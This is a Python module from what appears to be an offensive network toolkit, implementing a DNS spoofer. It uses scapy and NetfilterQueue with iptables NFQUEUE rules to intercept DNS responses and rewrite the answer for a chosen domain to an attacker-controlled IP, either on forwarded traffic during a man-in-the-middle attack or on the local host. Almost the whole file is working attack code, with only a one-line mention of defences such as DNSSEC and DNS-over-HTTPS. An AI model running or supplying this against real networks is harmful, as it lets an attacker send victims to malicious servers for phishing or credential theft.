"""DNS spoofer.

Intercepts DNS responses passing through the machine and rewrites the answer
for a chosen domain, so the victim resolves it to an attacker-controlled IP.
Assumes you are already man-in-the-middle (see ``arp_spoof``) for the remote
mode, or are redirecting your own host for the local mode.

Bugs fixed from the 2022 version:
  * ``choice`` was compared against the int ``2`` while ``input()`` returns a
    str — the remote branch could silently never fire. Now parsed cleanly.
  * iptables rules are always flushed on exit, even on errors.

Defence: DNSSEC, DNS-over-HTTPS/TLS, and not trusting the local resolver on an
untrusted network.
"""

from __future__ import annotations

import subprocess

import scapy.all as scapy

from ..console import console
from ._nfqueue import require_nfqueue

QUEUE_NUM = 0


def _build_handler(target_domain: str, redirect_ip: str):
    target = target_domain.encode()

    def process(packet) -> None:
        scapy_packet = scapy.IP(packet.get_payload())
        if scapy_packet.haslayer(scapy.DNSRR):
            qname = scapy_packet[scapy.DNSQR].qname
            if target in qname:
                console.print(
                    f"[accent][+] Spoofing[/accent] [info]{target_domain}[/info] "
                    f"-> [err]{redirect_ip}[/err]"
                )
                answer = scapy.DNSRR(rrname=qname, rdata=redirect_ip)
                scapy_packet[scapy.DNS].an = answer
                scapy_packet[scapy.DNS].ancount = 1
                # Let scapy reccompute lengths/checksums for the modified packet.
                del scapy_packet[scapy.IP].len
                del scapy_packet[scapy.IP].chksum
                del scapy_packet[scapy.UDP].len
                del scapy_packet[scapy.UDP].chksum
                packet.set_payload(bytes(scapy_packet))
        packet.accept()

    return process


def _add_iptables_rules(remote: bool) -> None:
    if remote:
        subprocess.call(f"iptables -I FORWARD -j NFQUEUE --queue-num {QUEUE_NUM}", shell=True)
        console.print("[info]Added FORWARD rule (remote / MITM mode).[/info]")
    else:
        subprocess.call(f"iptables -I OUTPUT -j NFQUEUE --queue-num {QUEUE_NUM}", shell=True)
        subprocess.call(f"iptables -I INPUT -j NFQUEUE --queue-num {QUEUE_NUM}", shell=True)
        console.print("[info]Added INPUT/OUTPUT rules (local mode).[/info]")


def run(target_domain: str, redirect_ip: str, remote: bool = True) -> None:
    """Spoof *target_domain* to *redirect_ip*.

    ``remote=True`` rewrites forwarded traffic (you are MITM for a victim);
    ``remote=False`` rewrites this host's own DNS.
    """
    NetfilterQueue = require_nfqueue()
    _add_iptables_rules(remote)
    queue = NetfilterQueue()
    queue.bind(QUEUE_NUM, _build_handler(target_domain, redirect_ip))
    console.print("[info]DNS spoofing active — Ctrl+C to stop.[/info]")
    try:
        queue.run()
    except KeyboardInterrupt:
        console.print("\n[warn]Stopping — flushing iptables...[/warn]")
    finally:
        subprocess.call("iptables --flush", shell=True)
        console.print("[ok]iptables flushed. Done.[/ok]")
